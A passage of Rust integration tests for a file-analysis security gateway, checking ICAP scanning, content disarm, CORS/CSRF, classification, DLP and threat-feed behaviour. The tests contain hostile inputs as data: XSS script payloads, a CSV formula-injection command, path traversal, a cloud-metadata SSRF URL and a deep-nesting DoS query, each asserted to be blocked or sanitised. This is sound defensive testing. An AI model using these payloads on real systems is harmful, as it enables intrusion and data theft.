    let strict_icap_hdr = read_icap_response_head(&mut reader).await;
    assert!(strict_icap_hdr.starts_with("ICAP/1.0 200 OK\r\n"));
    assert!(strict_icap_hdr
        .contains("X-Infection-Found: Type=0; Resolution=2; Threat=Gantry-Policy-Disallowed;"));
    assert!(strict_icap_hdr.contains("X-Gantry-CDR-Outcome: disallowed"));
    let strict_enc_line = strict_icap_hdr
        .lines()
        .find(|l| l.to_ascii_lowercase().starts_with("encapsulated:"))
        .expect("Encapsulated header");
    let strict_body_off: usize = strict_enc_line
        .split("res-body=")
        .nth(1)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    let mut strict_http_hdr = vec![0u8; strict_body_off];
    reader.read_exact(&mut strict_http_hdr).await.unwrap();
    let strict_http_hdr_str = String::from_utf8_lossy(&strict_http_hdr);
    assert!(
        strict_http_hdr_str.starts_with("HTTP/1.1 403 Forbidden\r\n"),
        "expected HTTP 403 block page, got: {strict_http_hdr_str}"
    );
    let block_body = read_icap_chunked(&mut reader).await;
    let block_json: Value = serde_json::from_slice(&block_body).expect("valid JSON block body");
    assert_eq!(block_json["blocked"], true);
    assert_eq!(block_json["outcome"], "disallowed");
    assert_eq!(block_json["policy"], "strict");

    // 5e. REQMOD with malicious HTML upload -> 200 OK + req-hdr/req-body sanitised
    let req_http_hdr = format!(
        "POST /upload/page.html HTTP/1.1\r\nHost: example.test\r\nContent-Type: text/html\r\nContent-Length: {}\r\n\r\n",
        evil_html.len()
    );
    let reqmod_evil = format!(
        "REQMOD icap://{icap_addr}/reqmod ICAP/1.0\r\n\
         Host: {icap_addr}\r\n\
         Connection: close\r\n\
         Encapsulated: req-hdr=0, req-body={}\r\n\
         \r\n\
         {req_http_hdr}\
         {:x}\r\n",
        req_http_hdr.len(),
        evil_html.len()
    );
    write_half.write_all(reqmod_evil.as_bytes()).await.unwrap();
    write_half.write_all(evil_html).await.unwrap();
    write_half.write_all(b"\r\n0\r\n\r\n").await.unwrap();
    write_half.flush().await.unwrap();

    let reqmod_icap_hdr = read_icap_response_head(&mut reader).await;
    assert!(reqmod_icap_hdr.starts_with("ICAP/1.0 200 OK\r\n"));
    assert!(reqmod_icap_hdr.contains("X-Gantry-CDR-Outcome: sanitised"));
    assert!(reqmod_icap_hdr.contains("Encapsulated: req-hdr=0, req-body="));
    let req_enc_line = reqmod_icap_hdr
        .lines()
        .find(|l| l.to_ascii_lowercase().starts_with("encapsulated:"))
        .expect("Encapsulated header");
    let req_body_off: usize = req_enc_line
        .split("req-body=")
        .nth(1)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    let mut req_out_hdr = vec![0u8; req_body_off];
    reader.read_exact(&mut req_out_hdr).await.unwrap();
    let req_out_body = read_icap_chunked(&mut reader).await;
    assert!(!String::from_utf8_lossy(&req_out_body)
        .to_ascii_lowercase()
        .contains("<script"));

    // Verify live `/api/v4/system/icap/` counters reflect all 5 ICAP requests
    let icap_status_req = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/system/icap/")
        .header(COOKIE, &admin_cookie)
        .body(Body::empty())
        .unwrap();
    let resp = icap_app.oneshot(icap_status_req).await.unwrap();
    assert_eq!(resp.status(), StatusCode::OK);
    let resp_bytes = to_bytes(resp.into_body(), 1024 * 1024).await.unwrap();
    let live_icap: Value = serde_json::from_slice(&resp_bytes).unwrap();
    assert_eq!(live_icap["api_response"]["enabled"], true);
    assert_eq!(live_icap["api_response"]["bind"], icap_addr.to_string());
    assert_eq!(live_icap["api_response"]["requests_total"], 5);
    assert_eq!(live_icap["api_response"]["clean_count"], 1);
    assert_eq!(live_icap["api_response"]["sanitised_count"], 2);
    assert_eq!(live_icap["api_response"]["disallowed_count"], 1);
    assert_eq!(live_icap["api_response"]["errors_count"], 0);

    // Trigger graceful shutdown on ICAP server
    let _ = shutdown_tx.send(true);
    icap_task.await.expect("ICAP server task joined cleanly");
}

#[tokio::test]
async fn security_threat_model_regressions() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_admin().await;

    // Create a TLP:CLEAR non-admin analyst
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/clear_analyst/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Clear Analyst",
                "password": "clear-password-123",
                "classification": "TLP:CLEAR",
                "is_admin": false
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    let (st, hdrs, _) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/login/",
            None,
            Some(json!({ "user": "clear_analyst", "password": "clear-password-123" })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let clear_cookie = hdrs
        .get(SET_COOKIE)
        .unwrap()
        .to_str()
        .unwrap()
        .split(';')
        .next()
        .unwrap()
        .to_string();

    // 1. Global HTTP Security Headers & NO permissive wildcard CORS reflection
    let req_cors = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami/")
        .header(COOKIE, &admin_cookie)
        .header("origin", "https://evil.attacker.example")
        .body(Body::empty())
        .unwrap();
    let (st, hdrs, _) = h.send(req_cors).await;
    assert_eq!(st, StatusCode::OK);
    assert!(
        hdrs.get("access-control-allow-origin").is_none(),
        "must not reflect arbitrary Origin headers by default"
    );
    assert_eq!(
        hdrs.get("x-content-type-options")
            .and_then(|v| v.to_str().ok()),
        Some("nosniff")
    );
    assert_eq!(
        hdrs.get("x-frame-options").and_then(|v| v.to_str().ok()),
        Some("DENY")
    );
    assert!(hdrs.get("content-security-policy").is_some());

    // 2. CSRF protection rejects cross-origin cookie-authenticated mutations
    let req_csrf = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/auth/apikey/")
        .header(COOKIE, &admin_cookie)
        .header("host", "gantry.local")
        .header("origin", "https://evil.attacker.example")
        .header(CONTENT_TYPE, "application/json")
        .body(Body::from(r#"{"name":"csrf-key","acl":["R","W","E"]}"#))
        .unwrap();
    let (st, _, _) = h.send(req_csrf).await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    // 3. Stored XSS via inline SVG prevented on raw file download
    let svg_payload = "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>";
    let (st, _, svg_sub) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({
                "content": svg_payload,
                "name": "xss.svg",
                "params": { "classification": "TLP:RED" }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let svg_sid = svg_sub["api_response"]["sid"].as_str().unwrap().to_string();
    let svg_sha = svg_sub["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();
    let _ = h
        .state
        .engine
        .wait_for_submission(&svg_sid, Duration::from_secs(20))
        .await
        .expect("wait svg sub");

    let req_svg_dl = Request::builder()
        .method(Method::GET)
        .uri(format!(
            "/api/v4/file/download/{svg_sha}/?encoding=raw&name=xss.svg"
        ))
        .header(COOKIE, &admin_cookie)
        .body(Body::empty())
        .unwrap();
    let (st, hdrs, _) = h.send(req_svg_dl).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        hdrs.get(CONTENT_TYPE).and_then(|v| v.to_str().ok()),
        Some("application/octet-stream"),
        "SVG must never be rendered inline as image/svg+xml"
    );
    assert!(
        hdrs.get(CONTENT_DISPOSITION)
            .and_then(|v| v.to_str().ok())
            .is_some_and(|v| v.starts_with("attachment;")),
        "SVG download must force Content-Disposition: attachment"
    );
    assert_eq!(
        hdrs.get("content-security-policy")
            .and_then(|v| v.to_str().ok()),
        Some("default-src 'none'; sandbox")
    );

    // 4. TLP:RED classification bypass & downgrade via submit_hash is blocked (uniform 404 anti-oracle)
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&clear_cookie),
            Some(json!({
                "sha256": svg_sha,
                "params": { "classification": "TLP:CLEAR" }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    let file_after = h.state.db().get_file(&svg_sha).unwrap().unwrap();
    assert!(
        file_after.classification.contains("RED"),
        "submit_hash must never downgrade TLP:RED classification: {}",
        file_after.classification
    );

    // 5. External Worker API rejects browser session cookies (401, stops CSRF) & native service collisions
    let (st, _, _) = h
        .json_req(
            Method::GET,
            &format!("/api/v1/service/file/{svg_sha}/"),
            Some(&clear_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // Even an admin session cookie must be rejected on worker endpoints (stops CSRF)
    let (st, _, _) = h
        .json_req(
            Method::PUT,
            "/api/v1/service/register/",
            Some(&admin_cookie),
            Some(json!({
                "name": "YaraScanner",
                "version": "9.9.9",
                "stage": "CORE",
                "category": "Antivirus",
                "accepts": "^$"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    // An explicit admin E-ACL API key authenticates to WorkerAuth and still blocks native collisions
    let (st, _, worker_key_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/apikey/",
            Some(&admin_cookie),
            Some(json!({ "name": "worker-e", "acl": ["R", "W", "E"] })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let worker_key = worker_key_resp["api_response"]["apikey"]
        .as_str()
        .unwrap()
        .to_string();
    let req_native_collision = Request::builder()
        .method(Method::PUT)
        .uri("/api/v1/service/register/")
        .header(AUTHORIZATION, format!("Bearer {worker_key}"))
        .header(CONTENT_TYPE, "application/json")
        .body(Body::from(
            json!({
                "name": "YaraScanner",
                "version": "9.9.9",
                "stage": "CORE",
                "category": "Antivirus",
                "accepts": "^$"
            })
            .to_string(),
        ))
        .unwrap();
    assert_eq!(
        h.send(req_native_collision).await.0,
        StatusCode::BAD_REQUEST
    );

    // 6. API Key ACL enforcement (read-only key cannot mutate or hit AdminUser) & Pass-the-Hash blocked
    let (st, _, ro_key_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/apikey/",
            Some(&admin_cookie),
            Some(json!({ "name": "ro-only", "acl": ["R"] })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let ro_key = ro_key_resp["api_response"]["apikey"]
        .as_str()
        .unwrap()
        .to_string();

    let req_ro_get = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami/")
        .header(AUTHORIZATION, format!("Bearer {ro_key}"))
        .body(Body::empty())
        .unwrap();
    assert_eq!(h.send(req_ro_get).await.0, StatusCode::OK);

    let req_ro_post = Request::builder()
        .method(Method::POST)
        .uri("/api/v4/auth/apikey/")
        .header(AUTHORIZATION, format!("Bearer {ro_key}"))
        .header(CONTENT_TYPE, "application/json")
        .body(Body::from(r#"{"name":"escalated","acl":["R","W","E"]}"#))
        .unwrap();
    assert_eq!(h.send(req_ro_post).await.0, StatusCode::FORBIDDEN);

    let req_ro_admin = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/list/")
        .header(AUTHORIZATION, format!("Bearer {ro_key}"))
        .body(Body::empty())
        .unwrap();
    assert_eq!(h.send(req_ro_admin).await.0, StatusCode::FORBIDDEN);

    // Pass-the-Hash: raw SHA-256 of the API key MUST NOT authenticate
    let stored_hash = gantry_store::hash_api_key(&ro_key);
    let req_pth = Request::builder()
        .method(Method::GET)
        .uri("/api/v4/user/whoami/")
        .header(AUTHORIZATION, format!("Bearer {stored_hash}"))
        .body(Body::empty())
        .unwrap();
    assert_eq!(h.send(req_pth).await.0, StatusCode::UNAUTHORIZED);

    // 7. SIEM sink ndjson_path traversal & cloud metadata SSRF blocked; GET /sinks admin-only
    let (st, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/system/sinks/",
            Some(&clear_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Traversal Sink",
                "kind": "elastic_ecs",
                "ndjson_path": "../../etc/evil.ndjson"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/system/sinks/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Metadata SSRF",
                "kind": "generic_webhook",
                "url": "http://169.254.169.254/latest/meta-data/"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    // 8. Lucene deep-nesting DoS query rejected gracefully (400 Bad Request, no stack overflow)
    let deep_query = format!("{}a{}", "(".repeat(200), ")".repeat(200));
    let (st, _, _) = h
        .json_req(
            Method::GET,
            &format!("/api/v4/search/submission/?query={deep_query}"),
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

#[tokio::test]
async fn enterprise_hardening_observability_cart_encrypted_zip_and_cdr_sandbox_e2e() {
    let h = TestHarness::new(false);

    // 1. /readyz unauthenticated probe + air-gapped CSP (zero Google Fonts)
    let (st, headers, body) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri("/readyz")
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let ready_json: Value = serde_json::from_slice(&body).unwrap();
    assert_eq!(ready_json["status"], "ready");
    assert_eq!(ready_json["datastore"], "ok");
    assert_eq!(ready_json["filestore"], "ok");
    let csp = headers
        .get("content-security-policy")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("");
    assert!(
        !csp.contains("fonts.googleapis.com") && !csp.contains("fonts.gstatic.com"),
        "CSP must be air-gap safe with zero external Google Fonts origins: {csp}"
    );

    // Login as admin + create analyst account
    let admin_cookie = h.login_admin().await;
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst_ops/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Ops Analyst",
                "password": "InitialPassword123!",
                "classification": "TLP:CLEAR",
                "is_admin": false
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // A create-only request for an existing username must be rejected, not overwrite the account.
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst_ops/",
            Some(&admin_cookie),
            Some(json!({
                "name": "Impostor",
                "password": "OverwritePassword789!",
                "is_admin": true,
                "create_only": true
            })),
        )
        .await;
    assert_eq!(st, StatusCode::CONFLICT);
    let analyst_cookie = h.login_as("analyst_ops", "InitialPassword123!").await;

    // 2. /metrics is admin-only by default and outputs Prometheus exposition text
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri("/metrics")
                .header(COOKIE, &analyst_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    let (st, mheaders, mbody) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri("/metrics")
                .header(COOKIE, &admin_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(mheaders
        .get(CONTENT_TYPE)
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .contains("text/plain"));
    let metrics_text = String::from_utf8_lossy(&mbody);
    assert!(metrics_text.contains("gantry_uptime_seconds"));
    assert!(metrics_text.contains("gantry_records_total{collection=\"users\"}"));
    assert!(metrics_text.contains("gantry_icap_requests_total"));

    // 3. /api/v4/system/audit/ is admin-only and records auth.login & user.create
    let (st, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/system/audit/",
            Some(&analyst_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::FORBIDDEN);

    let (st, _, audit_resp) = h
        .json_req(
            Method::GET,
            "/api/v4/system/audit/?limit=50",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let audit_items = audit_resp["api_response"]["items"].as_array().unwrap();
    assert!(audit_items.iter().any(|e| e["action"] == "auth.login"));
    assert!(audit_items.iter().any(|e| e["action"] == "user.create"));

    // 4. Self-service password change requires valid current_password, keeps the caller's own
    // session, and revokes every other session plus all API keys.
    let analyst_other_cookie = h.login_as("analyst_ops", "InitialPassword123!").await;
    let (st, _, analyst_key_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/auth/apikey/",
            Some(&analyst_cookie),
            Some(json!({ "name": "analyst-key", "acl": ["R"] })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let analyst_apikey = analyst_key_resp["api_response"]["apikey"]
        .as_str()
        .expect("raw apikey")
        .to_string();

    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst_ops/",
            Some(&analyst_cookie),
            Some(json!({ "password": "RotatedPassword456!" })),
        )
        .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst_ops/",
            Some(&analyst_cookie),
            Some(json!({
                "current_password": "WrongPassword!",
                "password": "RotatedPassword456!"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);

    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/analyst_ops/",
            Some(&analyst_cookie),
            Some(json!({
                "current_password": "InitialPassword123!",
                "password": "RotatedPassword456!"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);

    // The session that changed the password survives; other sessions and API keys are revoked.
    let (st, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/user/whoami/",
            Some(&analyst_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let (st, _, _) = h
        .json_req(
            Method::GET,
            "/api/v4/user/whoami/",
            Some(&analyst_other_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);
    let (st, _, _) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri("/api/v4/user/whoami/")
                .header(AUTHORIZATION, format!("Bearer {analyst_apikey}"))
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::UNAUTHORIZED);
    let _new_analyst_cookie = h.login_as("analyst_ops", "RotatedPassword456!").await;

    // 5. Submit sample & verify ZipCrypto-encrypted ("infected") ZIP + CaRT v1 downloads
    let sample_payload = b"GANTRY_SAMPLE_PAYLOAD_FOR_ENCRYPTED_ZIP_AND_CART_TEST_0123456789";
    let (st, _, submit_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/submit/",
            Some(&admin_cookie),
            Some(json!({
                "content": String::from_utf8_lossy(sample_payload),
                "name": "sample_payload.bin"
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "submit failed: {submit_resp}");
    let sha256 = submit_resp["api_response"]["files"][0]["sha256"]
        .as_str()
        .unwrap()
        .to_string();

    // 5a. Encrypted ZIP (`encoding=zip`)
    let (st, _, zip_bytes) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri(format!(
                    "/api/v4/file/download/{sha256}/?encoding=zip&name=sample_payload.bin"
                ))
                .header(COOKIE, &admin_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "encrypted zip download failed: {}",
        String::from_utf8_lossy(&zip_bytes)
    );
    let mut archive = zip::ZipArchive::new(std::io::Cursor::new(&zip_bytes)).unwrap();
    // Unencrypted read must fail because the entry is encrypted
    assert!(
        archive.by_index(0).is_err(),
        "ZIP entry must be password-encrypted"
    );
    let mut decrypted_entry = archive
        .by_index_decrypt(0, b"infected")
        .expect("decrypt with password 'infected'");
    let mut extracted = Vec::new();
    std::io::Read::read_to_end(&mut decrypted_entry, &mut extracted).unwrap();
    assert_eq!(extracted, sample_payload);

    // 5b. CaRT v1 neutered malware container (`encoding=cart`)
    let (st, cart_headers, cart_bytes) = h
        .send(
            Request::builder()
                .method(Method::GET)
                .uri(format!(
                    "/api/v4/file/download/{sha256}/?encoding=cart&name=sample_payload.bin"
                ))
                .header(COOKIE, &admin_cookie)
                .body(Body::empty())
                .unwrap(),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(cart_headers
        .get("content-disposition")
        .and_then(|v| v.to_str().ok())
        .unwrap_or("")
        .contains("sample_payload.bin.cart"));
    assert!(cart_bytes.len() > 38 + 28);
    assert_eq!(&cart_bytes[0..4], b"CART");
    assert_eq!(u16::from_le_bytes([cart_bytes[4], cart_bytes[5]]), 1);
    assert_eq!(
        &cart_bytes[cart_bytes.len() - 28..cart_bytes.len() - 24],
        b"TRAC"
    );
    // Raw plaintext must NOT appear inside the neutered CaRT container
    assert!(!cart_bytes
        .windows(b"GANTRY_SAMPLE_PAYLOAD".len())
        .any(|w| w == b"GANTRY_SAMPLE_PAYLOAD"));

    // 6. Isolated `gantry --cdr-worker` child process round-trip over stdin/stdout
    let bin_path = env!("CARGO_BIN_EXE_gantry");
    let policy = gantry_models::CdrPolicy::preset_default();
    let meta_json = serde_json::to_vec(&json!({
        "file_type": "code/html",
        "filename": "sandbox_test.html",
        "policy": policy,
    }))
    .unwrap();
    let dirty_html = b"<html><body><p>Hello</p><script>alert(1)</script></body></html>";

    let mut child = std::process::Command::new(bin_path)
        .arg("--cdr-worker")
        .stdin(std::process::Stdio::piped())
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::piped())
        .spawn()
        .expect("spawn gantry --cdr-worker");
    {
        use std::io::Write;
        let mut stdin = child.stdin.take().unwrap();
        stdin
            .write_all(&(meta_json.len() as u32).to_be_bytes())
            .unwrap();
        stdin.write_all(&meta_json).unwrap();
        stdin
            .write_all(&(dirty_html.len() as u32).to_be_bytes())
            .unwrap();
        stdin.write_all(dirty_html).unwrap();
    }
    let out = child.wait_with_output().expect("wait cdr-worker");
    assert!(
        out.status.success(),
        "gantry --cdr-worker failed: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let rep_len = u32::from_be_bytes(out.stdout[0..4].try_into().unwrap()) as usize;
    let rep: gantry_models::CdrAnalysisReport =
        serde_json::from_slice(&out.stdout[4..4 + rep_len]).unwrap();
    assert_eq!(rep.outcome, gantry_models::CdrOutcome::Sanitised);
    assert_eq!(out.stdout[4 + rep_len], 1u8);
    let san_len =
        u32::from_be_bytes(out.stdout[5 + rep_len..9 + rep_len].try_into().unwrap()) as usize;
    let san_str = String::from_utf8_lossy(&out.stdout[9 + rep_len..9 + rep_len + san_len]);
    assert!(!san_str.to_ascii_lowercase().contains("<script"));
    assert!(san_str.contains("Hello"));
}

#[tokio::test]
async fn gatekeeper_dlp_sbom_feeds_and_intel_e2e() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_as("admin", "test-admin-pw").await;

    // 1. Built-in Gatekeeper profiles seeded on boot
    let (st, _, profiles) = h
        .json_req(
            Method::GET,
            "/api/v4/gatekeeper/profile",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(profiles["api_response"]["total"].as_u64().unwrap() >= 4);

    // 2. Proactive DLP scan & inline redaction via REST v4 (masking invariant enforced)
    let raw_secret = "AKIAIOSFODNN7EXAMPLE";
    let (st, _, dlp_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/dlp/scan?policy=redact&redact=true",
            Some(&admin_cookie),
            Some(json!({
                "filename": "notes.txt",
                "content": format!("Deploy credential {raw_secret} for prod"),
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "dlp scan failed: {dlp_resp}");
    assert_eq!(dlp_resp["api_response"]["report"]["redacted"], true);
    assert!(!dlp_resp["api_response"]["report"]
        .to_string()
        .contains(raw_secret));
    let redacted_b64 = dlp_resp["api_response"]["redacted_base64"]
        .as_str()
        .unwrap();
    let redacted_bytes = base64::engine::general_purpose::STANDARD
        .decode(redacted_b64)
        .unwrap();
    let redacted_str = String::from_utf8_lossy(&redacted_bytes);
    assert!(!redacted_str.contains(raw_secret));
    assert!(redacted_str.contains("[REDACTED]"));

    // 3. SBOM & File-Based Vulnerability Assessment (Log4Shell detection + CycloneDX 1.5)
    let pom_xml = r#"<project><dependencies><dependency><groupId>org.apache.logging.log4j</groupId><artifactId>log4j-core</artifactId><version>2.14.1</version></dependency></dependencies></project>"#;
    let (st, _, sbom_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/sbom/assess",
            Some(&admin_cookie),
            Some(json!({
                "filename": "pom.xml",
                "content": pom_xml,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "sbom assess failed: {sbom_resp}");
    assert_eq!(
        sbom_resp["api_response"]["report"]["cyclonedx_json"]["bomFormat"],
        "CycloneDX"
    );
    assert!(sbom_resp["api_response"]["report"]["vulnerabilities"]
        .as_array()
        .unwrap()
        .iter()
        .any(|v| v["advisory_id"] == "CVE-2021-44228"));

    // 4. Unified 5-stage Gatekeeper evaluation:
    //    - `default` profile sanitizes CSV formula injection and allows clean output
    //    - `zero-trust` profile blocks DDE/strict CDR violations and Critical CVEs (Log4Shell)
    let (st, _, gk_csv) = h
        .json_req(
            Method::POST,
            "/api/v4/gatekeeper/evaluate?profile=default&run_scan=false",
            Some(&admin_cookie),
            Some(json!({
                "filename": "ledger.csv",
                "content": "item,formula\nA,=CMD|' /C calc'!A0\n",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "gatekeeper eval failed: {gk_csv}");
    assert_eq!(gk_csv["api_response"]["decision"]["allowed"], true);
    assert_eq!(gk_csv["api_response"]["decision"]["sanitized"], true);

    let (st, _, gk_zt_cve) = h
        .json_req(
            Method::POST,
            "/api/v4/gatekeeper/evaluate?profile=zero-trust&run_scan=false",
            Some(&admin_cookie),
            Some(json!({
                "filename": "pom.xml",
                "content": pom_xml,
            })),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "gatekeeper zero-trust eval failed: {gk_zt_cve}"
    );
    assert_eq!(gk_zt_cve["api_response"]["decision"]["allowed"], false);
    assert_eq!(
        gk_zt_cve["api_response"]["decision"]["final_action"],
        "block"
    );

    // 5. Open-Source Threat Feed import (MalwareBazaar SHA-256) + offline IOC lookup + TLP:RED block
    let bad_hash = "a".repeat(64);
    let (st, _, feed_resp) = h
        .json_req(
            Method::POST,
            "/api/v4/feeds/import",
            Some(&admin_cookie),
            Some(json!({
                "kind": "malware_bazaar_sha256",
                "source": "MalwareBazaar-Test",
                "data": format!("# comment\n{bad_hash}\n"),
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK, "feed import failed: {feed_resp}");
    assert_eq!(feed_resp["api_response"]["imported"], 1);

    // Older console builds sent the payload as `content`; the alias must keep working.
    let legacy_hash = "c".repeat(64);
    let (st, _, legacy_feed) = h
        .json_req(
            Method::POST,
            "/api/v4/feeds/import",
            Some(&admin_cookie),
            Some(json!({
                "kind": "malware_bazaar_sha256",
                "source": "MalwareBazaar-Legacy",
                "content": format!("{legacy_hash}\n"),
            })),
        )
        .await;
    assert_eq!(
        st,
        StatusCode::OK,
        "legacy content feed import failed: {legacy_feed}"
    );
    assert_eq!(legacy_feed["api_response"]["imported"], 1);

    let (st, _, ioc_hit) = h
        .json_req(
            Method::POST,
            "/api/v4/intel/ioc",
            Some(&admin_cookie),
            Some(json!({
                "ioc_type": "hash",
                "value": bad_hash,
                "classification": "TLP:CLEAR",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(ioc_hit["api_response"]["verdict"], "malicious");
    assert_eq!(ioc_hit["api_response"]["provider"], "local_badlist");

    let (st, _, ioc_tlp_red) = h
        .json_req(
            Method::POST,
            "/api/v4/intel/ioc",
            Some(&admin_cookie),
            Some(json!({
                "ioc_type": "ip",
                "value": "8.8.8.8",
                "classification": "TLP:RED",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(ioc_tlp_red["api_response"]["verdict"], "blocked_tlp");

    // The local badlist is still checked, because that sends nothing anywhere.
    let (st, _, known_and_restricted) = h
        .json_req(
            Method::POST,
            "/api/v4/intel/ioc",
            Some(&admin_cookie),
            Some(json!({
                "ioc_type": "hash",
                "value": bad_hash,
                "classification": "TLP:RED",
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(
        known_and_restricted["api_response"]["provider"],
        "local_badlist"
    );

    // 6. New MCP tools (`list_gatekeeper_profiles`)
    let (st, _, mcp_gk) = h
        .json_req(
            Method::POST,
            "/api/v4/mcp",
            Some(&admin_cookie),
            Some(json!({
                "jsonrpc": "2.0",
                "id": 99,
                "method": "tools/call",
                "params": {
                    "name": "list_gatekeeper_profiles",
                    "arguments": {}
                }
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(mcp_gk["result"]["isError"], false);
    assert!(mcp_gk["result"]["content"][0]["text"]
        .as_str()
        .unwrap()
        .contains("zero-trust"));
}

#[tokio::test]
async fn government_tender_pillars_cross_domain_sod_mfa_shares_idempotency_and_connectors_e2e() {
    let h = TestHarness::new(false);
    let admin_cookie = h.login_as("admin", "test-admin-pw").await;

    // Create a second user with the `approver` role (non-admin) to test true Separation of Duties
    let (st, _, _) = h
        .json_req(
            Method::POST,
            "/api/v4/user/reviewer_bob",
            Some(&admin_cookie),
            Some(json!({
                "name": "Reviewer Bob",
                "password": "reviewer-password-123",
                "classification": "TLP:RED",
                "roles": ["approver"],
                "is_admin": false,
                "is_active": true,
            })),
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    let bob_cookie = h.login_as("reviewer_bob", "reviewer-password-123").await;

    // 1. Directional policy list seeded
    let (st, _, policies) = h
        .json_req(
            Method::GET,
            "/api/v4/transfer/policy",
            Some(&admin_cookie),
            None,
        )
        .await;
    assert_eq!(st, StatusCode::OK);
    assert!(policies["api_response"]["total"].as_u64().unwrap() >= 3);

    // 2. Submit a High-to-Low transfer (`TLP:AMBER` -> `TLP:CLEAR`) with `Idempotency-Key`
    //    Under `bidirectional-controlled`, High-to-Low MUST be held in Quarantine for human approval!
    let idem_key = "idem-transfer-001";
    let body_bytes = serde_json::to_vec(&json!({
        "filename": "briefing.csv",
        "content": "heading,summary\nQ4,Sanitized executive briefing\n",
